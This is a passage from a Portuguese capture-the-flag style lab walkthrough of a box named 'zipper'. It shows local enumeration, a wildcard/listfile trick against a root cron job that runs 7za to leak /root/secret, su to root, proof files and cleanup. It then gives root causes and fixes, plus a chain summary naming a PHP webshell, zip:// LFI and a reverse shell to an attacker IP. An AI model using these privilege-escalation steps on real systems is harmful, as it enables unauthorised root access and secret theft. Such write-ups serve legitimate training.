O IP de origem do callback é o alvo. As mensagens sobre terminal e job control são esperadas em uma shell sem PTY e não invalidam o acesso. `id`, `whoami` e `pwd` foram digitados **no listener**, mas executados pelo Bash remoto.

## Fase 7 — Enumeração local e tarefa cron

### Fluxo remoto

```text
teclado no listener nc -> conexão TCP -> bash remoto como www-data -> comandos no alvo -> saída volta ao nc
```

### 7.1 Sistema, usuários, cron e SUID

Os comandos a seguir foram enviados pela shell já estabelecida.

**Objetivo:** usar utilitários nativos (`hostname`, `uname`, `cat`, `ps`, `sudo` e `find`) para mapear sistema, usuários interativos, agendamentos root e vetores locais.

**Payload executado no alvo — não executar isoladamente no atacante:**

```bash
printf '\n=== OS/HOST ===\n'; hostname; uname -a; cat /etc/os-release | head -6; printf '\n=== USERS ===\n'; grep -E '(/bin/bash|/bin/sh)$' /etc/passwd; printf '\n=== CRON ===\n'; cat /etc/crontab; ls -la /etc/cron.d /etc/cron.* 2>/dev/null; printf '\n=== PROCESSES 7Z/CRON ===\n'; ps auxww | grep -E '[c]ron|[7]z|zip'; printf '\n=== SUID/SUDO ===\n'; sudo -n -l 2>&1; find / -perm -4000 -type f 2>/dev/null
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `printf` | Imprime marcadores | Separar visualmente blocos na shell limitada |
| `;` | Executa o próximo comando independentemente do anterior | Coletar todas as categorias mesmo se uma falhar |
| `uname -a` | Mostra kernel e arquitetura | Contextualizar o host |
| `| head -6` | Limita a seis linhas | Guardar apenas identificação do OS |
| `grep -E '...$'` | Filtra contas cujo shell termina nos padrões | Identificar usuários interativos; `$` é fim de linha da regex, não variável shell |
| `/etc/cron.*` | Glob expandido pelo shell para diretórios cron | Listar agendamentos periódicos |
| `2>/dev/null` | Descarta erros de permissão | Evitar ruído sem esconder stdout útil |
| `[c]ron` e `[7]z` | Regex que casa com o processo, mas não com a própria linha do grep | Reduzir falso positivo |
| `sudo -n -l` | Lista permissões sem solicitar senha interativamente | Saber se há sudo sem travar a shell |
| `2>&1` | Junta stderr ao stdout | Registrar a mensagem do sudo |
| `find / -perm -4000 -type f` | Procura arquivos regulares SUID a partir da raiz | Verificar binários executados com UID do dono |

### Saída obtida relevante

```text
=== OS/HOST ===
zipper
Linux zipper 5.4.0-90-generic #101-Ubuntu SMP Fri Oct 15 20:00:55 UTC 2021 x86_64 x86_64 x86_64 GNU/Linux
NAME="Ubuntu"
VERSION="20.04.2 LTS (Focal Fossa)"

=== USERS ===
root:x:0:0:root:/root:/bin/bash

=== CRON ===
* *     * * *   root    bash /opt/backup.sh

=== PROCESSES 7Z/CRON ===
root  853  0.0  0.1  6812 3032 ? Ss 17:42 0:00 /usr/sbin/cron -f

=== SUID/SUDO ===
sudo: a password is required
```

> Saída truncada — o resultado real também listou os diretórios padrão de cron e todos os SUID encontrados. Nenhum deles superou a evidência direta do job root executado a cada minuto.

### Observação -> hipótese -> decisão

- **Observação:** `/etc/crontab` mostrou `root bash /opt/backup.sh` a cada minuto.
- **Restrição:** `sudo` exigia senha e só `root` tinha shell interativo.
- **Pergunta ofensiva:** o script root lê arquivos ou diretórios controláveis por `www-data`?
- **Hipótese:** um curinga sobre `/var/www/html/uploads` pode misturar expansão do shell com parsing especial do utilitário de backup.
- **Próximo teste:** ler o script e as permissões do diretório antes de criar qualquer artefato.

### 7.2 Script de backup

**Objetivo:** inspecionar o caminho revelado pelo crontab e localizar diretórios graváveis relacionados.

**Payload executado no alvo — não executar isoladamente no atacante:**

```bash
printf '\n=== BACKUP SCRIPT ===\n'; ls -la /opt /opt/backup.sh; cat -n /opt/backup.sh; printf '\n=== TARGET DIRS ===\n'; find / -maxdepth 3 -type d -writable 2>/dev/null | sort; printf '\n=== PROOFS LOCATIONS ===\n'; find / -maxdepth 3 -type f \( -name 'local.txt' -o -name 'proof.txt' -o -name 'flag*.txt' \) -ls 2>/dev/null
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `ls -la` | Mostra dono, grupo e permissões, inclusive ocultos | Verificar se script e diretório eram alteráveis |
| `cat -n` | Lê o arquivo numerando linhas | Referenciar precisamente o comando vulnerável |
| `find / -maxdepth 3 -type d -writable` | Busca diretórios graváveis até três níveis | Relacionar o job a entrada controlável |
| `| sort` | Ordena a saída | Facilitar inspeção manual |
| `\(` e `\)` | Escapam os parênteses para que cheguem ao `find` | Agrupar os três nomes pesquisados |
| `-o` | OU lógico do `find` | Aceitar qualquer nome de prova |
| `flag*.txt` | Glob interpretado pelo próprio `find` por estar entre aspas | Abranger nomes iniciados por `flag` |
| `-ls` | Mostra metadados dos arquivos encontrados | Descobrir caminho e permissão antes de ler |

### Saída obtida

> ⚠️ A linha 4 abaixo é código lido do script root e executado automaticamente pelo cron; não foi um `rm` disparado manualmente nesta exploração. O risco é limitado aos arquivos `*.tmp` do diretório de uploads.

```text
-rwxr-xr-x 1 root root 153 Aug 12  2021 /opt/backup.sh

/opt:
drwxr-xr-x  2 root root 4096 Jul 17 17:48 backups

1  #!/bin/bash
2  password=`cat /root/secret`
3  cd /var/www/html/uploads
4  rm *.tmp
5  7za a /opt/backups/backup.zip -p$password -tzip *.zip > /opt/backups/backup.log

=== TARGET DIRS ===
/tmp
/var/tmp
/var/www/html

=== PROOFS LOCATIONS ===
271835 4 -rwx------ 1 www-data www-data 33 Jul 17 17:42 /var/www/local.txt
```

> Saída truncada — a lista real de diretórios graváveis também continha caminhos virtuais como `/dev/shm` e `/proc/...`.

### Como interpretar a linha vulnerável

| Trecho | Interpretação |
|---|---|
| ``password=`cat /root/secret` `` | O shell root lê o segredo e guarda seu conteúdo; as crases são substituição de comando |
| `cd /var/www/html/uploads` | O glob será expandido dentro do diretório controlado por `www-data` |
| `7za a` | Atualiza/cria um arquivo 7-Zip |
| `-p$password` | Usa o segredo lido como senha do ZIP de backup |
| `-tzip` | Define o formato do arquivo como ZIP |
| `*.zip` | O shell expande para todos os nomes terminados em `.zip` antes de iniciar `7za` |
| `> /opt/backups/backup.log` | Sobrescreve stdout do job no log a cada execução |

O script em si era root e não gravável. A entrada, entretanto, vinha de um diretório `www-data`. Esse é um limite de confiança quebrado.

## Fase 8 — Prova local

O `find` anterior revelou `/var/www/local.txt`, portanto o caminho não surgiu por adivinhação.

**Payload executado no alvo — não executar isoladamente no atacante:**

```bash
printf '\n=== LOCAL PROOF ===\n'; cat /var/www/local.txt; printf '\n=== UPLOAD PERMS/FILES ===\n'; ls -la /var/www/html/uploads | tail -20
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `cat /var/www/local.txt` | Lê a prova previamente descoberta | Confirmar o objetivo de acesso inicial |
| `ls -la /var/www/html/uploads` | Mostra dono e artefatos do diretório explorável | Validar controle por `www-data` antes do link |
| `| tail -20` | Exibe as vinte últimas linhas | Manter a listagem curta |

### Saída obtida

```text
=== LOCAL PROOF ===
b9d03be2a5c360879a888bf3edf988c0

=== UPLOAD PERMS/FILES ===
drwxr-xr-x 2 www-data www-data 4096 Jul 17 17:48 .
-rw-r--r-- 1 www-data www-data    0 Aug 12  2021 @enox.zip
lrwxrwxrwx 1 www-data www-data   12 Aug 12  2021 enox.zip -> /root/secret
-rw-r--r-- 1 www-data www-data  187 Jul 17 17:47 upload_1784310421.zip
```

Já existiam `@enox.zip` e `enox.zip` no estado inicial do laboratório. Eles foram preservados; o artefato criado nesta sessão recebeu outro nome.

## Fase 9 — Leitura arbitrária via wildcard e listfile

### Conceito do bug

Há duas interpretações sucessivas:

1. O shell root transforma `*.zip` numa lista de nomes existentes.
2. O `7za` recebe cada nome. Para ele, um argumento começando por `@` é um **listfile**: o conteúdo do arquivo diz quais caminhos adicionar.

Se `@root.zip` for um link simbólico para `/root/secret`, o processo root consegue seguir o link e ler o segredo. O conteúdo `WildCardsGoingWild` é interpretado como nome de arquivo a incluir. Como esse nome não existe, aparece em `backup.log` como aviso “No more files”. O erro funciona como canal de leitura.

### 9.1 Criação do link

> ⚠️ Este comando cria um link no diretório processado por um cron root. O nome foi escolhido para não sobrescrever os artefatos preexistentes e foi removido ao final.

**Payload executado no alvo — não executar isoladamente no atacante:**

```bash
cd /var/www/html/uploads && ln -s /root/secret '@root.zip' && ls -la '@root.zip'; date
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `cd /var/www/html/uploads` | Entra no diretório usado pelo cron | Garantir que o glob encontre o link |
| `&&` | Só continua se o passo anterior funcionar | Não validar/criar no diretório errado |
| `ln -s` | Cria link simbólico | Apontar um nome controlável para arquivo só legível por root |
| `/root/secret` | Alvo do link | O próprio script revelou esse caminho na linha 2 |
| `'@root.zip'` | Nome literal começando por `@` e terminando por `.zip` | Passar pelo glob e ativar o parser de listfile |
| `ls -la` | Verifica destino, dono e nome | Confirmar o artefato antes de esperar o cron |
| `; date` | Executa `date` mesmo após a cadeia anterior | Registrar em qual minuto o link foi criado |

### Saída obtida

```text
lrwxrwxrwx 1 www-data www-data 12 Jul 17 17:48 @root.zip -> /root/secret
Fri Jul 17 17:48:31 UTC 2026
```

### 9.2 Leitura do log após o cron

**Payload executado no alvo — não executar isoladamente no atacante:**

```bash
for i in 1 2 3 4 5 6; do date; tail -25 /opt/backups/backup.log 2>&1; grep -q 'enox' /opt/backups/backup.log 2>/dev/null && break; sleep 10; done
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `for i in 1 ... 6` | Faz no máximo seis consultas | Cobrir até aproximadamente um minuto |
| `tail -25` | Mostra o fim do log | Onde o 7-Zip grava avisos do job atual |
| `2>&1` | Junta erros à saída | Não perder erro de leitura do log |
| `grep -q 'enox'` | Testa silenciosamente por um marcador | Condição de parada escolhida na sessão |
| `2>/dev/null` | Descarta stderr do teste | Manter o polling legível |
| `&& break` | Interrompe o laço se o grep tiver sucesso | Evitar espera desnecessária |
| `sleep 10` | Aguarda dez segundos | Não consultar continuamente enquanto o cron de um minuto roda |

### Saída obtida relevante

```text
Fri Jul 17 17:48:42 UTC 2026
7-Zip (a) [64] 16.02
...
Scan WARNINGS for files and folders:

WildCardsGoingWild : No more files
----------------
Scan WARNINGS: 1
```

> Saída truncada — o log real também mostrou abertura de `/opt/backups/backup.zip`, cinco arquivos lidos e tamanho final de 1.589 bytes. O polling continuou até seis iterações porque a condição buscava `enox`, texto que não aparecia no log; o segredo já havia sido obtido na primeira saída mostrada.

### Resultado e decisão

O dado bruto `WildCardsGoingWild : No more files` é exatamente o efeito esperado quando o conteúdo do listfile vira um caminho inexistente. Não houve decodificação: `WildCardsGoingWild` já era o conteúdo literal de `/root/secret`. Como só `root` possuía shell interativo, a hipótese seguinte era testar esse segredo como senha de root via `su`.

## Fase 10 — Acesso root e prova final

### 10.1 PTY e autenticação

A reverse shell inicial avisou que não tinha terminal. `su` precisa ler senha de um TTY, portanto foi criado um pseudo-terminal.

**Objetivo:** usar o módulo `pty` do `python3` presente no alvo para anexar `/bin/bash` a um pseudo-terminal.

**Payload executado no alvo — não executar isoladamente no atacante:**

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

| Parâmetro/elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `python3 -c` | Executa código Python fornecido na linha | Evitar criar outro arquivo no alvo |
| `import pty` | Carrega suporte a pseudo-terminal | Fornecer TTY ao shell |
| `pty.spawn("/bin/bash")` | Inicia Bash ligado ao PTY | Permitir prompt de senha do `su` |
| `\"` | Aspas duplas escapadas dentro do texto Python | Delimitar `/bin/bash` sem encerrar a camada externa |

Em seguida, no shell remoto:

```text
www-data@zipper:/var/www/html/uploads$ su - root
Password: WildCardsGoingWild
root@zipper:~#
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `su - root` | Autentica como root e carrega seu ambiente de login | Validar o segredo vazado e obter shell privilegiada |
| `WildCardsGoingWild` | Senha digitada no prompt interativo | Valor obtido do log; não foi enviado por pipe nem gravado em comando |

### 10.2 Identidade e descoberta da prova

**Payload executado no alvo — não executar isoladamente no atacante:**

```bash
printf '\n=== ROOT VALIDATION ===\n'; id; whoami; hostname; pwd; ls -la /root
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `id` | Mostra UID, GID e grupos | Prova objetiva do privilégio |
| `whoami` | Mostra o nome efetivo | Confirma `root` em forma legível |
| `hostname` | Identifica a máquina | Vincula a prova ao alvo `zipper` |
| `pwd` | Mostra o diretório atual | Confirma ambiente de login `/root` |
| `ls -la /root` | Lista arquivos e permissões | Descobrir `proof.txt` antes da leitura |

### Saída obtida relevante

```text
=== ROOT VALIDATION ===
uid=0(root) gid=0(root) groups=0(root)
root
zipper
/root
-rwx------ 1 root root 33 Jul 17 17:42 proof.txt
-rwx------ 1 root root 19 Aug 12  2021 secret
```

> Saída truncada — a listagem real também continha arquivos padrão do perfil e diretórios `.ssh`, `.local` e `snap`.

Agora que `ls` revelou o nome, a prova foi lida:

**Payload executado no alvo — não executar isoladamente no atacante:**

```bash
cat /root/proof.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `/root/proof.txt` | Arquivo descoberto na listagem anterior | Confirmar o objetivo root do laboratório |

### Saída obtida

```text
3738da9e89fc11518c7a1884b7516d67
```

## Fase 11 — Validação de artefatos e limpeza

### 11.1 Validação local pós-exploração

Esta verificação foi executada depois de obter root; ela documenta o ciclo de vida do payload sem fingir que ocorreu antes.

**Objetivo:** usar `ls`, `sha256sum` e `unzip` para registrar tamanho, integridade e conteúdo do artefato mantido na máquina atacante.

```bash
ls -l /root/lab-192.168.134.229/probe.php /root/lab-192.168.134.229/probe.zip && sha256sum /root/lab-192.168.134.229/probe.php /root/lab-192.168.134.229/probe.zip && unzip -l /root/lab-192.168.134.229/probe.zip
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `ls -l` | Registra tamanho e metadados | Confirmar os dois arquivos locais |
| `&&` | Só avança após sucesso | Não calcular/listar artefato ausente |
| `sha256sum` | Calcula hash SHA-256 | Identificar exatamente os bytes usados |
| `unzip -l` | Lista membros sem extrair | Confirmar `probe.php` na raiz do ZIP local |

### Saída obtida

```text
-rw-rw-r-- 1 root root  81 Jul 17 13:46 /root/lab-192.168.134.229/probe.php
-rw-rw-r-- 1 root root 239 Jul 17 13:46 /root/lab-192.168.134.229/probe.zip
c584dfa0b38f50506e928bcaf873c9d722b9191b2f9e460f1de98497bf1f38d6  /root/lab-192.168.134.229/probe.php
4d3b1364a8c5614cb72d3afd41ca48f84bdbda678da9512ce54dbbbb4db03dfb  /root/lab-192.168.134.229/probe.zip
Archive: /root/lab-192.168.134.229/probe.zip
Length  Date       Time   Name
81      2026-07-17 13:46  probe.php
```

> Saída truncada — foram omitidas apenas as linhas decorativas do rodapé do `unzip -l`; a contagem real era um arquivo e 81 bytes.

### 11.2 Limpeza no alvo

> ⚠️ O comando `rm` abaixo remove apenas o link simbólico criado nesta sessão. Os artefatos preexistentes `@enox.zip` e `enox.zip`, bem como os ZIPs gerados pela aplicação, foram preservados.

**Payload executado no alvo — não executar isoladamente no atacante:**

```bash
ls -l /var/www/html/uploads/@root.zip; rm -- /var/www/html/uploads/@root.zip; test ! -e /var/www/html/uploads/@root.zip && echo '@root.zip removido'
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| `ls -l` | Mostra o link antes de apagar | Resolver o alvo exato antes da ação destrutiva |
| `;` | Executa as etapas sequencialmente | Registrar, remover e verificar |
| `rm --` | Remove o nome; `--` encerra opções | Impedir que nome especial seja interpretado como flag |
| `test ! -e` | Confirma que o caminho não existe | Validar a limpeza |
| `&& echo` | Só imprime confirmação se o teste passar | Não declarar remoção sem prova |

### Saída obtida

```text
lrwxrwxrwx 1 www-data www-data 12 Jul 17 17:48 /var/www/html/uploads/@root.zip -> /root/secret
@root.zip removido
```

O link criado nesta sessão foi removido e não é recuperável como arquivo independente; ele apenas apontava para `/root/secret`, que não foi removido nem modificado.

## Troubleshooting

| Sintoma real | Causa observada | Correção aplicada |
|---|---|---|
| `Could not open ... directory-list-2.3-medium.txt` | Wordlist ausente nessa instalação | Usado o caminho existente `raft-medium-directories.txt` |
| `file=../../../../etc/passwd` devolveu corpo vazio | A inclusão não entregava arquivo arbitrário cru; a estrutura indicava sufixo/restrição PHP | Usado `zip://...#probe`, cujo membro final virou `probe.php` |
| Upload de `probe.zip` criou outro ZIP | A aplicação comprime todo arquivo recebido | Enviado `probe.php` diretamente para o servidor gerar o ZIP útil |
| `rg: command not found` no pipeline | `rg` não estava disponível naquele shell de execução | Repetido com `grep -oE`, disponível |
| Reverse shell mostrou “no job control” | O Bash veio por socket, sem PTY | Criado PTY com `python3` antes do `su` |
| Polling não encerrou após o vazamento | Condição procurava `enox`, mas o log trazia o conteúdo `WildCardsGoingWild` | A evidência já estava visível; as seis consultas terminaram pelo limite do laço |

## Causas-raiz e correções

| Vulnerabilidade | Causa-raiz | Efeito | Correção recomendada |
|---|---|---|---|
| Upload inseguro | Arquivos controlados pelo usuário são aceitos e arquivados com nome previsível em área web | Atacante coloca PHP dentro de ZIP alcançável | Allowlist de tipos reais, renomeação fora do webroot, armazenamento não executável e inspeção do conteúdo |
| LFI / wrapper abuse | Parâmetro `file` controla inclusão PHP e permite wrappers | Leitura e execução de membro PHP em ZIP | Remover inclusão dinâmica; mapear IDs para templates fixos; desabilitar wrappers desnecessários; nunca concatenar entrada do usuário em `include` |
| Webshell/RCE | Conteúdo enviado chega ao interpretador PHP e chama `system()` | Execução como `www-data` | Impedir que upload alcance interpretador; permissões mínimas; bloquear extensão/conteúdo executável em profundidade |
| Cron com wildcard | Job root usa glob em diretório controlado por usuário | Nomes especiais viram opções/listfiles para `7za` | Não usar glob em dados não confiáveis; gerar lista segura com validação; usar diretório root-only e `--` quando suportado |
| Link simbólico seguido por root | O job processa entradas controladas sem impedir symlinks | Leitura de `/root/secret` | Rejeitar links com `find -type f`, validar inode/caminho, executar backup com usuário sem privilégio |
| Senha root reutilizável em arquivo | `/root/secret` contém senha aceita pelo `su` e ainda é usada em linha de comando do backup | Vazamento leva diretamente a root | Usar segredo exclusivo de backup, não reutilizar senha de login, desabilitar login root por senha e rotacionar o segredo |

## Cadeia de exploração

```text
192.168.134.229:80 (Apache / Zipper)
  -> HTML revela index.php?file=home e campo multipart img[]
  -> upload direto de probe.php
  -> servidor cria uploads/upload_1784310421.zip
  -> file=zip://uploads/upload_1784310421.zip#probe
  -> probe.php executa cmd=id como www-data
  -> reverse shell para 192.168.45.240:4444
  -> /etc/crontab revela root bash /opt/backup.sh a cada minuto
  -> script executa 7za ... *.zip em uploads controlado por www-data
  -> @root.zip -> /root/secret é tratado como listfile
  -> backup.log revela WildCardsGoingWild
  -> su - root aceita o segredo
  -> uid=0 e /root/proof.txt
```

## Glossário

| Termo | Explicação |
|---|---|
| Apache | Servidor HTTP que hospedava a aplicação Zipper |
| Bash | Shell usado pelo alvo e pela reverse shell |
| Callback | Conexão iniciada pelo alvo de volta ao listener atacante |
| Cron | Agendador de tarefas do Unix/Linux |
| CVE | Identificador público de vulnerabilidade; esta cadeia não dependeu de um CVE específico |
| GID | Identificador numérico de grupo no Linux |
| GET | Método HTTP em que parâmetros normalmente seguem na query string |
| Glob/wildcard | Padrão como `*.zip` que o shell expande para nomes de arquivo |
| HTTP | Protocolo usado para acessar e explorar a aplicação web |
| LFI | Local File Inclusion; inclusão de arquivo local controlada por entrada do usuário |
| Listfile | Arquivo que o 7-Zip lê como uma lista de caminhos quando o argumento começa por `@` |
| MIME | Metadado que descreve o tipo de conteúdo enviado por HTTP |
| NSE | Nmap Scripting Engine, motor dos scripts usados por `-sC` |
| OS | Operating System; sistema operacional |
| POST | Método HTTP usado pelo formulário para enviar arquivos |
| PTY | Pseudo-terminal que fornece comportamento de terminal a uma shell por socket |
| Query string | Parte da URL após `?`, composta por parâmetros como `file` e `cmd` |
| RCE | Remote Code Execution; execução remota de código no alvo |
| Regex | Expressão regular usada para filtrar e capturar texto |
| Reverse shell | Shell em que o alvo inicia a conexão de volta ao atacante |
| Root | Conta administrativa de UID 0 no Linux |
| SHA-256 | Função hash usada para identificar os artefatos locais |
| Shell | Interpretador de comandos |
| SUID | Permissão que executa um binário com o UID de seu dono |
| TCP | Protocolo de transporte usado por SSH, HTTP e pela reverse shell |
| TTY | Interface de terminal exigida por programas interativos como `su` |
| UID | Identificador numérico de usuário no Linux |
| URL encoding | Codificação como `%23` para transportar caracteres reservados em URL |
| VPN | Rede privada usada para rotear o atacante até o laboratório |
| Webshell | Código acessado via web que executa comandos no servidor |
| Wrapper `zip://` | Esquema PHP que acessa arquivos dentro de um ZIP |
| ZIP / 7-Zip | Formato de arquivo compactado / utilitário que o cron usava para o backup |

## Checklist final

- [x] Varri todas as portas, em vez de assumir apenas 80/22?
- [x] Li o HTML e identifiquei método, `enctype`, campo real e parâmetro GET?
- [x] Testei a LFI com arquivo conhecido e interpretei também respostas vazias?
- [x] Verifiquei se a aplicação altera/compacta o arquivo após o upload?
- [x] Obtive o nome gerado pelo output, sem adivinhar timestamp?
- [x] Separei “arquivo ZIP enviado” de “ZIP produzido pelo servidor”?
- [x] Confirmei RCE com marcador e `id` antes de abrir reverse shell?
- [x] Descobri o IP de callback pela rota real até o alvo?
- [x] Distingui terminal atacante, transporte HTTP e comando remoto?
- [x] Li `/etc/crontab` e o script referenciado antes de explorar?
- [x] Verifiquei permissões do diretório consumido pelo job root?
- [x] Considerei a interpretação do glob pelo shell e do `@arquivo` pelo 7-Zip?
- [x] Descobri as provas com `find`/`ls` antes de usar `cat`?
- [x] Validei `uid=0(root)` e a prova final?
- [x] Removi somente o artefato criado por esta sessão?

## Auditoria obrigatória

Tabela preenchida após as buscas concretas descritas no padrão vigente:

| Bloco | Item | Status | Ação tomada |
|---|---|---|---|
| A | A1 Frontmatter | PENDENTE | Auditoria ainda não executada |
| A | A2 Índice | PENDENTE | Auditoria ainda não executada |
| A | A3 Pré-requisitos | PENDENTE | Auditoria ainda não executada |
| A | A4 Como pensar | PENDENTE | Auditoria ainda não executada |
| A | A5 Glossário | PENDENTE | Auditoria ainda não executada |
| A | A6 Checklist | PENDENTE | Auditoria ainda não executada |
| A | A7 Causa-raiz | PENDENTE | Auditoria ainda não executada |
| B | B1–B14 verificações textuais | PENDENTE | Auditoria ainda não executada |
| C | C1–C2 glossário | PENDENTE | Auditoria ainda não executada |
| D | D1–D3 ordem e linearidade | PENDENTE | Auditoria ainda não executada |
| E | E1–E2 ferramentas | PENDENTE | Auditoria ainda não executada |
| F | F1–F4 auditoria humana | PENDENTE | Auditoria ainda não executada |
